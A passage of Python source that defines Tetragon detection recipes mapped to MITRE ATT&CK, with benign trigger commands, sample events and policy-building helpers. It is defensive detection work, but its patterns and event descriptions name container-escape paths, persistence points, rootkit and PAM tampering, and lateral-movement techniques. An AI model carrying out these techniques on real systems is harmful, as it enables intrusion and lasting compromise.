        enforce="Kills the process that connects. In a pod with a mesh sidecar that can be the sidecar, which cuts off the whole pod. "
                "A default-deny NetworkPolicy is the better block; this shows which process tried.",
        events=[
            hit("connect", "/usr/local/bin/app", "203.0.113.50:443", "an upload to a public address"),
            hit("connect", "/tmp/kworker", "198.51.100.23:3333", "a miner calling its pool"),
            hit("connect", JAVA, "[::ffff:203.0.113.50]:443", "the same upload from Java, in mapped form"),
            ok("connect", "/usr/local/bin/app", "10.0.5.20:5432", "the database"),
            ok("connect", JAVA, "[::ffff:10.0.5.20]:5432", "Java reaching the same database through an IPv6 socket"),
            ok("connect", "/usr/local/bin/app", "127.0.0.1:3500", "a call to a sidecar on localhost"),
            gap("connect", "/usr/bin/curl", "10.0.4.12:3128", "the same upload through an internal proxy"),
        ]),
    dict(
        id="exec-from-temp-directory", title="Program run from /tmp, /var/tmp or /dev/shm (dropped miner)",
        tactic="Impact", techniques=["T1496.001", "T1105"],
        **execs("Prefix", "/tmp/", "/var/tmp/", "/dev/shm/"), binaries=None,
        why="Cryptominers and other dropped programs need a directory that anyone can write to. Programs that belong in the image do not live there.",
        misses=["A script passed to an interpreter (sh /tmp/x.sh): the program that runs is the shell.", "Programs that run from memory without a file (memfd).", "Other writable directories, such as the application's own."],
        false_positives=["go test and go run, which build under /tmp.", "Installers and build tools that unpack themselves there."],
        tune="A read-only root filesystem with a noexec /tmp volume removes the technique, not just the sign of it.",
        trigger=EXEC_WEB + "sh -c 'cp /bin/ls /tmp/ls && /tmp/ls; rm -f /tmp/ls'",
        enforce="The program fails to start. Sensible for anything that is not a build environment.",
        events=[
            hit("exec", "/usr/bin/bash", "/tmp/xmrig", "a miner in /tmp"),
            hit("exec", "/usr/bin/dash", "/dev/shm/.k/kworker", "hidden in shared memory under a kernel-like name"),
            ok("exec", "/usr/bin/bash", "/usr/bin/ls", "an ordinary command"),
            ok("file_write", "/usr/local/bin/app", "/tmp/upload.bin", "writing a file there is normal"),
            gap("exec", "/usr/bin/bash", "/usr/bin/dash", "sh /tmp/x.sh: the program is the shell"),
            gap("exec", "/usr/bin/bash", "/app/uploads/xmrig", "another writable directory"),
        ]),
    # ------------------------------------------------------------ persistence
    dict(
        id="cron-write", title="Cron job written",
        tactic="Persistence", techniques=["T1053.003"],
        **write("Prefix", "/etc/cron", "/var/spool/cron/"), binaries=None,
        why="A line in a cron file brings the attacker back after their process is gone. The prefix /etc/cron covers crontab, cron.d, cron.hourly and the rest.",
        misses=[f"A file prepared elsewhere and moved into place, {RENAME}.", "The node's cron directories through a hostPath mount, where the path starts with the mount point.",
                "Kubernetes CronJob objects, which are created through the API."],
        false_positives=["Package installs and configuration management on nodes.", "People editing their crontab."],
        tune="Containers rarely run cron at all, so in pods every hit deserves a look.",
        trigger=EXEC_WEB + "sh -c 'mkdir -p /etc/cron.d && echo \"# test\" > /etc/cron.d/zz-test; rm /etc/cron.d/zz-test'",
        enforce="The write fails with EPERM. An empty file may still appear, because creating one is a separate step. " + TRUNCATE,
        events=[
            hit("file_write", "/usr/bin/bash", "/etc/cron.d/update", "a job that downloads and runs a script"),
            hit("file_write", "/usr/bin/crontab", "/var/spool/cron/crontabs/tmp.Xa41", "crontab writes a temporary file first"),
            ok("file_read", "/usr/sbin/cron", "/etc/crontab", "cron reading its own files"),
            gap("file_write", "/usr/bin/bash", "/tmp/job", "written elsewhere, then moved into /etc/cron.d"),
            gap("file_write", "/usr/bin/bash", "/host/etc/cron.d/update", "the node's cron through a hostPath mount"),
        ]),
    dict(
        id="systemd-unit-write", title="systemd unit written on a node",
        tactic="Persistence", techniques=["T1543.002"],
        **write("Prefix", "/etc/systemd/system/", "/run/systemd/system/", "/usr/lib/systemd/system/", "/lib/systemd/system/"), binaries=None,
        why="A unit file can make a program start with the node, as root, outside Kubernetes.",
        misses=[f"Unit files moved into place, {RENAME}.", "User-level units under a home directory.", "A container writing through a hostPath mount, where the path starts with the mount point."],
        false_positives=["Package upgrades, cloud-init and node bootstrap scripts.", "Configuration management."],
        tune="It is quietest on nodes built from images, where these files seldom change after boot.",
        trigger="echo '# test' | sudo tee /etc/systemd/system/zz-test.service > /dev/null; sudo rm /etc/systemd/system/zz-test.service   # on a node",
        no_enforce="It concerns the node itself, where package upgrades and the kubelet's installer write the same files.",
        events=[
            hit("file_write", "/usr/bin/tee", "/etc/systemd/system/metrics-helper.service", "a new service with a dull name"),
            hit("file_write", "/usr/bin/vim", "/usr/lib/systemd/system/cron.service", "editing a shipped unit"),
            ok("file_read", "/usr/lib/systemd/systemd", "/etc/systemd/system/kubelet.service", "systemd loading a unit"),
            gap("file_write", "/usr/bin/bash", "/host/etc/systemd/system/x.service", "through a hostPath mount"),
            gap("file_write", "/usr/bin/bash", "/root/.config/systemd/user/x.service", "a user-level unit"),
        ]),
    dict(
        id="ssh-authorized-keys-write", title="SSH authorized_keys changed",
        tactic="Persistence", techniques=["T1098.004"],
        **write("Postfix", "/.ssh/authorized_keys", "/.ssh/authorized_keys2"), binaries=None,
        why="One added line gives lasting SSH access. The recipe matches the end of the path, so it covers every user and also the node's files seen through a hostPath mount.",
        misses=[f"A new file moved over the old one, {RENAME}.", "Keys served by AuthorizedKeysCommand or stored in another configured file."],
        false_positives=["cloud-init and cloud guest agents that manage keys on nodes.", "ssh-copy-id and configuration management."],
        tune="Pods have almost no reason to touch this file. Start there.",
        trigger=EXEC_WEB + "sh -c 'mkdir -p /tmp/t/.ssh && echo test > /tmp/t/.ssh/authorized_keys; rm -r /tmp/t'",
        enforce="The write fails with EPERM in the chosen namespace. Nodes are not affected. " + TRUNCATE,
        events=[
            hit("file_write", "/usr/bin/bash", "/root/.ssh/authorized_keys", "adding a key for root"),
            hit("file_write", "/bin/busybox", "/host/home/ubuntu/.ssh/authorized_keys", "from a pod to a node user, through a hostPath mount"),
            ok("file_read", "/usr/sbin/sshd", "/root/.ssh/authorized_keys", "sshd checking a login"),
            ok("file_write", "/usr/bin/ssh", "/root/.ssh/known_hosts", "ssh remembering a server"),
            gap("file_write", "/usr/bin/bash", "/root/.ssh/new", "written under another name, then moved"),
        ]),
    dict(
        id="local-account-change", title="Local account files changed",
        tactic="Persistence", techniques=["T1136.001"],
        **write("Equal", "/etc/passwd", "/etc/passwd+", "/etc/shadow", "/etc/shadow+", "/etc/group", "/etc/group+"), binaries=None,
        why="A second user with ID 0 is a quiet back door. useradd does not write /etc/passwd itself: it writes /etc/passwd+ and renames it. The recipe lists both names.",
        misses=["Editors and sed -i, which write a temporary file under another name and rename it.", "Accounts in LDAP or the cloud."],
        false_positives=["Images for arbitrary user IDs (common on OpenShift) that append a line to /etc/passwd on startup.", "Package installs that create service users."],
        tune="A read-only root filesystem stops this in containers.",
        trigger=EXEC_WEB + "sh -c 'useradd cbtest && userdel cbtest'   # in a throwaway pod",
        enforce="Good for images that run as a fixed user. Check the startup scripts of OpenShift images first. "
                "A denied write can still leave a damaged file: a script that runs echo ... > /etc/passwd empties it, because truncation happens when the file is opened.",
        events=[
            hit("file_write", "/usr/bin/bash", "/etc/passwd", "echo appending a user with ID 0"),
            hit("file_write", "/usr/sbin/useradd", "/etc/passwd+", "useradd's real write"),
            ok("file_read", "/usr/bin/ls", "/etc/passwd", "ls turning IDs into names"),
            gap("file_write", "/usr/bin/sed", "/etc/sedK2xPq1", "sed -i writes a temporary file, then renames it"),
        ]),
    dict(
        id="web-root-write", title="File written into the web root (web shell)",
        tactic="Persistence", techniques=["T1505.003"],
        **write("Prefix", "/var/www/", "/usr/share/nginx/html/", "/usr/local/apache2/htdocs/"), binaries=None,
        why="A web shell can be a single script file in a directory the server publishes. When the site comes with the image, nothing should write there later.",
        misses=["Directories outside these paths that the server also runs scripts from.", "Files stored elsewhere first and then moved, which is how PHP usually handles uploads.", "Changes made to the files in the image or the Git repository."],
        false_positives=["WordPress and similar systems updating themselves or caching pages.", "Jobs that publish content into a shared volume."],
        tune="List your own document root. For a CMS, match only the directories with code.",
        trigger=EXEC_WEB + "sh -c 'echo test > /usr/share/nginx/html/zz-test.html; rm /usr/share/nginx/html/zz-test.html'",
        enforce="Right for sites that are part of the image. Not for a CMS that updates itself. " + TRUNCATE,
        events=[
            hit("file_write", "/usr/local/sbin/php-fpm", "/var/www/html/wp-content/cache.php", "a script dropped through a vulnerable plugin"),
            hit("file_write", "/usr/bin/curl", "/usr/share/nginx/html/x.php", "fetched straight into the web root"),
            ok("file_read", "/usr/sbin/nginx", "/usr/share/nginx/html/index.html", "serving the site"),
            ok("file_write", "/usr/sbin/nginx", "/var/log/nginx/access.log", "logging"),
            gap("file_write", "/usr/local/sbin/php-fpm", "/tmp/phpA1b2C3", "an upload saved in /tmp and then moved"),
        ]),
    dict(
        id="system-binary-write", title="System program replaced or added",
        tactic="Persistence", techniques=["T1554", "T1036.005"],
        **write("Prefix", "/bin/", "/sbin/", "/usr/bin/", "/usr/sbin/", "/usr/local/bin/", "/usr/local/sbin/"),
        binaries=b_not("/usr/bin/dpkg", "/usr/bin/rpm", "/usr/bin/dnf5", "/usr/bin/microdnf", "/sbin/apk"),
        why="A changed ls or sshd can hide everything else, and a new program in /usr/bin looks as if it belongs there. As a rule, only package managers write to these directories.",
        misses=[f"A file written elsewhere and moved in, {RENAME}.", "Changes to shared libraries under /lib and /usr/lib."],
        false_positives=["pip and npm install, which put scripts into /usr/local/bin.", "Node bootstrap scripts and installers that copy a binary.",
                         "dnf 4 and yum on Fedora and RHEL. They are Python programs, and Tetragon names a script's interpreter, so their writes come from /usr/bin/python3.x and cannot be excluded by name."],
        tune="A read-only root filesystem is the better fix. Use this for the containers that cannot have one.",
        trigger=EXEC_WEB + "sh -c 'echo test > /usr/local/bin/zz-test; rm /usr/local/bin/zz-test'",
        enforce="The write fails with EPERM. It is limited to one namespace because the same rule on nodes would break upgrades. " + TRUNCATE,
        events=[
            hit("file_write", "/usr/bin/cp", "/usr/bin/ls", "replacing ls"),
            hit("file_write", "/usr/bin/curl", "/usr/local/bin/kube-helper", "a new tool with a believable name"),
            ok("file_write", "/usr/bin/dpkg", "/usr/bin/jq.dpkg-new", "a package install"),
            ok("exec", "/usr/bin/bash", "/usr/bin/ls", "running a program is not writing it"),
            gap("file_write", "/usr/bin/cp", "/usr/lib/x86_64-linux-gnu/libc.so.6", "a library, not a program"),
            gap("file_write", "/usr/bin/curl", "/tmp/ls", "downloaded to /tmp, then moved into /usr/bin"),
        ]),
    dict(
        id="ld-preload-write", title="/etc/ld.so.preload changed",
        tactic="Execution", techniques=["T1574.006"],
        **write("Postfix", "/etc/ld.so.preload"), binaries=None,
        why="A library named in this file is loaded into every dynamically linked program that starts. Userland rootkits use it to hide processes and steal passwords. Most systems do not have the file at all.",
        misses=["The LD_PRELOAD environment variable, which needs no file.", "Extra library directories added under /etc/ld.so.conf.d.", f"A file moved into place, {RENAME}."],
        false_positives=["A few monitoring and compatibility agents that install themselves this way."],
        tune="Expect silence from this one. Treat a hit as an incident until you know the installer.",
        trigger=EXEC_WEB + "sh -c 'mkdir -p /tmp/t/etc && echo > /tmp/t/etc/ld.so.preload; rm -r /tmp/t'   # matches by the end of the path, touches nothing real",
        enforce="Very few programs write this file, so denying it is low risk.",
        events=[
            hit("file_write", "/usr/bin/bash", "/etc/ld.so.preload", "installing a userland rootkit"),
            hit("file_write", "/usr/bin/bash", "/host/etc/ld.so.preload", "the node's file through a hostPath mount"),
            ok("file_read", "/usr/bin/ls", "/etc/ld.so.preload", "the loader reads the file when a program starts"),
            gap("file_write", "/usr/bin/bash", "/etc/ld.so.conf.d/zz.conf", "a different way to load a library"),
            gap("exec", "/usr/bin/bash", "/usr/bin/ls", "LD_PRELOAD set in the environment: an ordinary exec"),
        ]),
    # ------------------------------------------------------------ defense impairment
    dict(
        id="pam-config-write", title="PAM login modules changed",
        tactic="Defense Impairment", techniques=["T1556.003"],
        **write("Prefix", "/etc/pam.d/", "/lib/x86_64-linux-gnu/security/", "/usr/lib/x86_64-linux-gnu/security/", "/lib64/security/", "/usr/lib64/security/", "/usr/lib/security/"),
        binaries=None,
        why="PAM decides whether a password is right. A changed module can accept a master password, or save every password typed.",
        misses=[f"A module moved into place, {RENAME}.", "ARM nodes on Debian or Ubuntu, where the directory is /usr/lib/aarch64-linux-gnu/security. Swap it in."],
        false_positives=["Package upgrades on nodes.", "authselect, pam-auth-update and configuration management."],
        tune="Compare hits with your patch window: a change outside it is the interesting one.",
        trigger="echo '# test' | sudo tee /etc/pam.d/zz-test > /dev/null; sudo rm /etc/pam.d/zz-test   # on a node",
        no_enforce="It matters on nodes, where a denied write during a package upgrade can leave login broken.",
        events=[
            hit("file_write", "/usr/bin/cp", "/usr/lib/x86_64-linux-gnu/security/pam_unix.so", "replacing the password module"),
            hit("file_write", "/usr/bin/bash", "/etc/pam.d/sshd", "adding a module to SSH logins"),
            ok("file_read", "/usr/sbin/sshd", "/etc/pam.d/sshd", "a normal login"),
            gap("file_write", "/usr/bin/cp", "/usr/lib/aarch64-linux-gnu/security/pam_unix.so", "the same on an ARM node"),
        ]),
    dict(
        id="security-agent-config-write", title="Security agent or audit configuration changed",
        tactic="Defense Impairment", techniques=["T1685"],
        **write("Prefix", "/etc/tetragon/", "/etc/falco/", "/etc/audit/", "/etc/rsyslog"), binaries=None,
        why="Attackers try to blind the sensors before they make noise. This watches the configuration files of Tetragon itself, Falco, auditd and rsyslog on nodes.",
        misses=["Policies deleted through the Kubernetes API. Watch tracingpolicies in the API server's audit log.", "The agent being killed or its image being replaced.", "Files moved into place or deleted."],
        false_positives=["Configuration management and package upgrades."],
        tune="Send these events off the node, so that an attacker there cannot remove them.",
        trigger="echo '# test' | sudo tee /etc/audit/zz-test > /dev/null; sudo rm /etc/audit/zz-test   # on a node with auditd",
        no_enforce="It covers the agents' own files on nodes. A block could stop an agent from being fixed or upgraded.",
        events=[
            hit("file_write", "/usr/bin/sed", "/etc/audit/rules.d/sedA1", "sed -i works in the same directory, so it is seen"),
            hit("file_write", "/usr/bin/bash", "/etc/falco/falco_rules.local.yaml", "adding an exception for the attacker's tool"),
            ok("file_read", "/usr/sbin/auditd", "/etc/audit/auditd.conf", "auditd starting"),
            gap("connect", "/usr/local/bin/kubectl", "10.96.0.1:443", "kubectl delete tracingpolicy goes through the API"),
        ]),
    # ------------------------------------------------------------ privilege escalation, escape
    dict(
        id="mount-in-container", title="Filesystem mounted from inside a container (escape)",
        tactic="Privilege Escalation", techniques=["T1611"],
        **syscall("sys_mount"), audit_namespace=DEFAULT_NS,
        binaries=b_in(*both("mount", "busybox"), "/usr/bin/nsenter", "/usr/bin/unshare", "/usr/bin/bash", "/usr/bin/python3.11", "/usr/bin/python3.12", "/usr/bin/python3.13"),
        why="A privileged container can mount the node's disk and read or change everything on it. Ordinary workloads do not mount anything.",
        misses=["mount from util-linux 2.39 and later, which prefers the newer mount interface (fsopen, move_mount). Add the escape tools recipe, which sees the mount program start.",
                "A purpose-built attack tool. Only the listed programs are matched.", "Disks the pod already has through hostPath."],
        false_positives=["Storage sidecars and FUSE helpers that call mount.", "Containers that build images."],
        tune="The audit variant is limited to a namespace too: on the node, the kubelet runs mount for volumes and would flood you.",
        trigger=EXEC_WEB + "busybox mount -t tmpfs none /mnt   # fails without CAP_SYS_ADMIN, and the attempt is still seen",
        enforce="mount fails with EPERM for the listed programs. The container runtime is not on the list, so pods still start.",
        events=[
            hit("syscall", "/usr/bin/mount", "sys_mount", "mounting the node's disk from a privileged pod"),
            hit("syscall", "/bin/busybox", "sys_mount", "the same on Alpine"),
            ok("syscall", "/usr/bin/runc", "sys_mount", "the runtime setting up the container"),
            gap("syscall", "/tmp/escape", "sys_mount", "a purpose-built tool"),
            gap("syscall", "/usr/bin/mount", "sys_move_mount", "the newer mount interface"),
        ]),
    dict(
        id="kernel-helper-write", title="Kernel helper path overwritten (escape)",
        tactic="Privilege Escalation", techniques=["T1611"],
        **write("Postfix", "/sys/kernel/core_pattern", "/sys/kernel/modprobe", "/sys/kernel/uevent_helper", "/release_agent", "/binfmt_misc/register", "/sysrq-trigger"),
        binaries=None,
        why="Through most of these files the kernel can be told to run a program as root on the node, so one write from a privileged container is an escape. "
            "The last one, sysrq-trigger, can crash the node. Matching the end of the path also catches /proc mounted somewhere else.",
        misses=["Escapes through a kernel bug, the container runtime or a mounted socket.", "A write made after the file was bind-mounted under another name."],
        false_positives=["Node tuning DaemonSets and crash-dump collectors that set core_pattern.", "qemu-user-static, which registers emulators through binfmt_misc."],
        tune="Expect a few hits while nodes boot and few after that.",
        trigger=EXEC_WEB + "sh -c 'mkdir -p /tmp/t && echo > /tmp/t/release_agent; rm -r /tmp/t'   # matches by the end of the path, touches nothing real",
        enforce="Application namespaces have no business here. Keep node tuning in its own namespace.",
        events=[
            hit("file_write", "/usr/bin/bash", "/proc/sys/kernel/core_pattern", "pointing crash dumps at the attacker's program"),
            hit("file_write", "/usr/bin/dash", "/tmp/cgrp/release_agent", "the cgroup v1 release_agent escape"),
            hit("file_write", "/usr/bin/bash", "/host/proc/sysrq-trigger", "through the node's /proc"),
            ok("file_read", "/usr/bin/cat", "/proc/sys/kernel/core_pattern", "reading the setting"),
            ok("file_write", "/usr/sbin/sysctl", "/proc/sys/net/core/somaxconn", "ordinary network tuning"),
            gap("connect", "/usr/bin/curl", "10.0.3.17:2375", "escape through an open Docker daemon; see that recipe"),
        ]),
    dict(
        id="escape-tool-exec", title="nsenter, unshare, chroot or mount started (escape tools)",
        tactic="Privilege Escalation", techniques=["T1611"],
        **execs("Equal", "/usr/bin/nsenter", "/usr/bin/unshare", "/usr/sbin/chroot", "/usr/bin/chroot", "/sbin/capsh", "/usr/sbin/capsh", "/bin/mount", "/usr/bin/mount"),
        binaries=None, audit_namespace=DEFAULT_NS,
        why="nsenter -t 1 steps from a privileged container that shares the node's process list straight onto the node, and chroot /host does the same for a mounted disk. unshare, capsh and mount are the usual preparation.",
        misses=["The system calls used directly by another program.", "busybox versions of these tools, whose path is /bin/busybox."],
        false_positives=["Storage, network and tuning DaemonSets that use these tools by design.", "kubectl debug sessions."],
        tune="Limited to a namespace because nodes run mount and nsenter all day. Use it on application namespaces.",
        trigger=EXEC_WEB + "unshare --version",
        enforce="Denies the tools in application namespaces. Leave storage and network namespaces out.",
        events=[
            hit("exec", "/usr/bin/bash", "/usr/bin/nsenter", "nsenter -t 1 -a from a privileged pod"),
            hit("exec", "/usr/bin/dash", "/usr/sbin/chroot", "chroot into the mounted node disk"),
            ok("exec", "/usr/bin/bash", "/usr/bin/lsns", "listing namespaces changes nothing"),
            gap("exec", "/bin/busybox", "/bin/busybox", "busybox nsenter on Alpine"),
            gap("syscall", "/tmp/escape", "sys_setns", "the system call made directly"),
        ]),
    dict(
        id="ptrace-injection", title="Process attached to with ptrace",
        tactic="Privilege Escalation", techniques=["T1055.008"],
        **syscall("sys_ptrace"), binaries=b_not(*DEBUGGERS),
        why="ptrace lets one process control another: read its memory, change its code, act with its identity. Outside debugging it is rare in production.",
        misses=["process_vm_writev and writes to /proc/<pid>/mem, which change memory without ptrace. The process memory recipe covers the second.", "A debugger from the excluded list in the attacker's hands."],
        false_positives=["Crash reporters, profilers and JVM tools that attach to a process.", "Sandboxes that are built on ptrace."],
        tune="If no one debugs in production, remove gdb, strace and dlv from the excluded list one by one until only a path that does not exist is left.",
        trigger=EXEC_WEB + "python3 -c 'import ctypes; ctypes.CDLL(None).ptrace(0, 0, 0, 0)'   # asks to be traced, harmless; needs Python in the image",
        enforce="ptrace fails with EPERM for everything except the listed debuggers.",
        events=[
            hit("syscall", "/usr/bin/python3.12", "sys_ptrace", "injecting code into another process"),
            hit("syscall", "/tmp/.x", "sys_ptrace", "a purpose-built injector"),
            ok("syscall", "/usr/bin/gdb", "sys_ptrace", "a debugger on the excluded list"),
            gap("syscall", "/tmp/.x", "sys_process_vm_writev", "the same injection without ptrace"),
        ]),
    dict(
        id="process-memory-write", title="Another process's memory changed through /proc",
        tactic="Privilege Escalation", techniques=["T1055.009"],
        **write("Postfix", "/mem"), binaries=b_not(*DEBUGGERS),
        why="Writing to /proc/<pid>/mem changes a running program without ptrace and without touching its file on disk. The same match covers /dev/mem.",
        misses=["process_vm_writev, which needs no file."],
        false_positives=["Debuggers that are not on the excluded list.", "Any file named mem."],
        tune="Deploy it together with the ptrace recipe. Each covers part of the other's blind spot.",
        trigger=EXEC_WEB + "sh -c 'echo test > /tmp/mem; rm /tmp/mem'",
        enforce="Nothing in an application namespace should do this.",
        events=[
            hit("file_write", "/usr/bin/python3.12", "/proc/1/mem", "patching the main process"),
            hit("file_write", "/usr/bin/dd", "/dev/mem", "physical memory, where the kernel still allows it"),
            ok("file_write", "/usr/bin/gdb", "/proc/2210/mem", "a debugger setting a breakpoint"),
            ok("file_write", "/usr/local/bin/app", "/var/lib/app/mem.db", "a file whose name only starts with mem"),
            gap("syscall", "/usr/bin/python3.12", "sys_process_vm_writev", "the same change by system call"),
        ]),
    dict(
        id="interpreter-setuid", title="Script interpreter changes its user ID",
        tactic="Privilege Escalation", techniques=["T1548.001"],
        **syscall("sys_setuid"),
        binaries=b_in("/usr/bin/python3.11", "/usr/bin/python3.12", "/usr/bin/python3.13", "/usr/local/bin/python3.11", "/usr/local/bin/python3.12", "/usr/local/bin/python3.13",
                      "/usr/bin/perl", *both("bash", "dash")),
        why="An interpreter that was left with a setuid bit or the CAP_SETUID capability becomes root in one line. Interpreters seldom change their user ID otherwise.",
        misses=["setresuid and setreuid, which do the same with other system calls.", "Compiled setuid programs.", "The policy does not look at the target ID, so dropping to a normal user looks like becoming root."],
        false_positives=["Python application servers, such as gunicorn, that start as root and drop to a service user."],
        tune="Run servers as a non-root user from the start (runAsNonRoot: true) and that noise goes away.",
        trigger=EXEC_WEB + "python3 -c 'import os; os.setuid(os.getuid())'   # changes nothing, still seen; needs Python in the image",
        no_enforce="It cannot tell gaining root from giving it up. Blocking would keep servers from dropping their privileges.",
        events=[
            hit("syscall", "/usr/bin/python3.12", "sys_setuid", "python with CAP_SETUID becoming root"),
            hit("syscall", "/usr/bin/perl", "sys_setuid", "the same in Perl"),
            ok("syscall", "/usr/bin/sudo", "sys_setuid", "sudo doing its job"),
            gap("syscall", "/usr/bin/python3.12", "sys_setresuid", "a sibling system call"),
        ]),
    dict(
        id="kernel-module-tool-exec", title="Kernel module tool started",
        tactic="Privilege Escalation", techniques=["T1547.006", "T1611"],
        **execs("Equal", "/bin/kmod", "/usr/bin/kmod", "/sbin/insmod", "/usr/sbin/insmod", "/sbin/modprobe", "/usr/sbin/modprobe"), binaries=None,
        why="A kernel module runs with full control of the node, below everything that watches it. insmod and modprobe are usually symlinks to kmod, so kmod is on the list.",
        misses=["A program that loads the module itself through finit_module.", "busybox insmod, whose path is /bin/busybox."],
        false_positives=["GPU, storage and network DaemonSets that load drivers.", "kube-proxy in IPVS mode.", "Nodes while they boot.",
                         "lsmod and modinfo, which only read. Where they are links to kmod, the resolved program is kmod too."],
        tune="List which DaemonSets load modules. Anything else is a finding.",
        trigger=EXEC_WEB + "modprobe --version   # needs kmod in the image",
        enforce="Denies the tools in application namespaces. Drivers belong to infrastructure namespaces.",
        events=[
            hit("exec", "/usr/bin/bash", "/usr/bin/kmod", "insmod, after the symlink is resolved"),
            hit("exec", "/usr/bin/dash", "/sbin/insmod", "a distribution that ships insmod as its own file"),
            ok("exec", "/usr/bin/bash", "/usr/sbin/sysctl", "another administration tool"),
            gap("syscall", "/tmp/.x", "sys_finit_module", "a program loading the module itself"),
            gap("exec", "/bin/busybox", "/bin/busybox", "busybox insmod on Alpine"),
        ]),
    # ------------------------------------------------------------ discovery, lateral movement
    dict(
        id="network-scanner-exec", title="Network scanner started",
        tactic="Discovery", techniques=["T1046"],
        **execs("Equal", "/usr/bin/nmap", "/usr/local/bin/nmap", "/usr/bin/masscan", "/usr/local/bin/masscan", "/usr/sbin/zmap", "/usr/local/sbin/zmap"), binaries=None,
        why="After the first pod, an attacker maps the network. Application images seldom contain port scanners, so one that runs was probably brought in.",
        misses=["Scans made with bash, netcat or a small custom program.", "A scanner downloaded under another name. If it runs from /tmp, the temp directory recipe sees it."],
        false_positives=["Planned security tests.", "Monitoring tools that use nmap for discovery."],
        tune="Use it together with the temp directory recipe.",
        trigger=EXEC_WEB + "nmap --version   # needs an image that contains nmap",
        enforce="The scanner fails to start.",
        events=[
            hit("exec", "/usr/bin/bash", "/usr/bin/nmap", "scanning the pod network"),
            hit("exec", "/usr/bin/dash", "/usr/bin/masscan", "a fast scan of the service range"),
            ok("exec", "/usr/bin/bash", "/usr/bin/ping", "a simple reachability check"),
            gap("exec", "/usr/bin/bash", "/tmp/n", "a scanner under another name"),
            gap("connect", "/usr/bin/bash", "10.0.3.17:22", "a port check made by bash itself"),
        ]),
    dict(
        id="kubelet-api-access", title="Connection to the kubelet's API",
        tactic="Discovery", techniques=["T1613", "T1609"],
        **tcp("DPort", "10250", "10255"), binaries=None,
        why="The kubelet on every node lists its pods and can run commands in them. Port 10255 is the old read-only port and needs no login. Application pods have no reason to call either.",
        misses=["The same information taken from the Kubernetes API server.", "A kubelet configured to use other ports."],
        false_positives=["metrics-server, Prometheus and other monitoring agents.", "The API server, for kubectl logs and kubectl exec."],
        tune="Leave out the namespaces of your monitoring stack.",
        trigger=EXEC_WEB + "curl -sk -m 2 https://127.0.0.1:10250/",
        enforce="Kills the process that connects. Not for the namespaces that run monitoring.",
        events=[
            hit("connect", "/usr/bin/curl", "10.0.0.11:10250", "asking a node to run a command in another pod"),
            hit("connect", "/usr/bin/python3.12", "10.0.0.11:10255", "listing pods through the read-only port"),
            ok("connect", "/usr/local/bin/app", "10.0.0.11:9100", "a metrics endpoint on the same node"),
            gap("connect", "/usr/bin/curl", "10.96.0.1:443", "the same question put to the API server"),
        ]),
    dict(
        id="ssh-lateral-movement", title="Pod connects to an SSH server",
        tactic="Lateral Movement", techniques=["T1021.004"],
        **tcp("DPort", "22"), binaries=None,
        why="Services in a cluster usually talk over their own ports, not SSH. A pod reaching for port 22 may be trying a stolen key on the next machine.",
        misses=["SSH servers on another port.", "Movement through the Kubernetes API or a remote management tool."],
        false_positives=["Git over SSH, SFTP jobs and Ansible.", "Administrators using SSH from a node."],
        tune="Switch Git to HTTPS, or leave out the namespaces that deploy code.",
        trigger=EXEC_WEB + "bash -c 'exec 3<>/dev/tcp/127.0.0.1/22'",
        enforce="Kills the process that connects. Check for Git and SFTP jobs first.",
        events=[
            hit("connect", "/usr/bin/ssh", "10.0.0.12:22", "trying a key on a node"),
            hit("connect", "/usr/bin/python3.12", "10.0.0.13:22", "a script guessing passwords"),
            ok("connect", "/usr/bin/git", "203.0.113.9:443", "Git over HTTPS"),
            gap("connect", "/usr/bin/ssh", "10.0.0.12:2222", "an SSH server on another port"),
        ]),
]


# ---------------------------------------------------------------- build and gates

def recipe_ir(r: dict[str, Any], mode: str) -> IR:
    """The IR of one variant. Enforcement always carries a scope: the recipe's pod label, or the example namespace."""
    enforce = mode == "enforce"
    hook = HOOKS[r["hook"]]
    labels = r.get("enforce_labels" if enforce else "audit_labels") or {}
    ns = (None if labels else DEFAULT_NS) if enforce else r.get("audit_namespace")
    return {
        "family": hook.family, "hook": hook.call, "mode": mode,
        "enforce_action": ("Override" if hook.override_capable else "Sigkill") if enforce else None,
        "namespace": ns, "pod_labels": dict(labels), "binaries": r["binaries"], "match": r["match"],
        "name": f"{r['id']}-{mode}",
    }


def read_back_problems(ir: IR, text: str) -> list[str]:
    """Does the English name everything in the policy, say deny when it denies, and 'other than' when it excludes?"""
    if not text:
        return ["no read-back"]
    out = []
    words = {w.rstrip(".") for w in re.findall(r"[^\s,()]+", text)}
    for m in ir["match"]:
        if m["index"] == 0:
            out += [f"read-back does not mention {v}" for v in m["values"] if v not in words]
    for b in (ir["binaries"] or {}).get("values", []):
        if b not in words and b.rsplit("/", 1)[-1] not in words:
            out.append(f"read-back does not mention binary {b}")
    negated = bool(re.search(r"other than|outside|^Only allow|^Exec allowlist", text))
    wants = any(m["operator"].startswith("Not") for m in ir["match"]) or (ir["binaries"] or {}).get("operator") == "NotIn"
    if negated != wants:
        out.append(f"read-back negation is {negated}, policy negation is {wants}")
    denies = bool(re.match(r"(Kill|Terminate|SIGKILL|Block|Deny|Prevent|Reject)\b", text) or text.endswith("Block everything else."))
    if denies != (ir["mode"] == "enforce"):
        out.append(f"read-back has the wrong mode: {text}")
    return out


def header(r: dict[str, Any], mode: str, ir: IR) -> str:
    lines = [f"TetraScribe cookbook: {r['title']}", "MITRE ATT&CK: " + ", ".join(f"{t} ({ATTACK[t][0]})" for t in r["techniques"])]
    if mode == "audit":
        lines.append("Audit only: it reports and blocks nothing.")
    else:
        needs = "CONFIG_BPF_KPROBE_OVERRIDE" + (" and kernel 5.7 or later" if ir["hook"].startswith("security_") else "")
        what = f"denies the call with EPERM (needs {needs})" if ir["enforce_action"] == "Override" else "kills the process"
        lines.append(f"Enforcement: it {what}. Run the audit variant first.")
    if ir["namespace"]:
        lines.append(f"Change the namespace: \"{ir['namespace']}\" is an example.")
    if ir["pod_labels"]:
        lines.append("Change the pod label: \"" + ", ".join(f"{k}: {v}" for k, v in ir["pod_labels"].items()) + "\" is an example.")
    lines.append(f"What it misses and what trips it by accident: cookbook/index.json, recipe {r['id']}")
    return "".join(f"# {x}\n" for x in lines)


def build_variant(r: dict[str, Any], mode: str) -> tuple[dict[str, Any], list[str]]:
    ir = recipe_ir(r, mode)
    where = f"{r['id']} ({mode})"
    problems = [f"{where}: {e}" for e in validate_ir(ir)]
    for m in ir["match"]:
        if dict(HOOKS[ir["hook"]].args).get(m["index"]) in FILE_ARG_TYPES and len(m["values"]) > MAX_FILE_VALUES:
            problems.append(f"{where}: {len(m['values'])} values in one file filter, Tetragon documents at most {MAX_FILE_VALUES}")
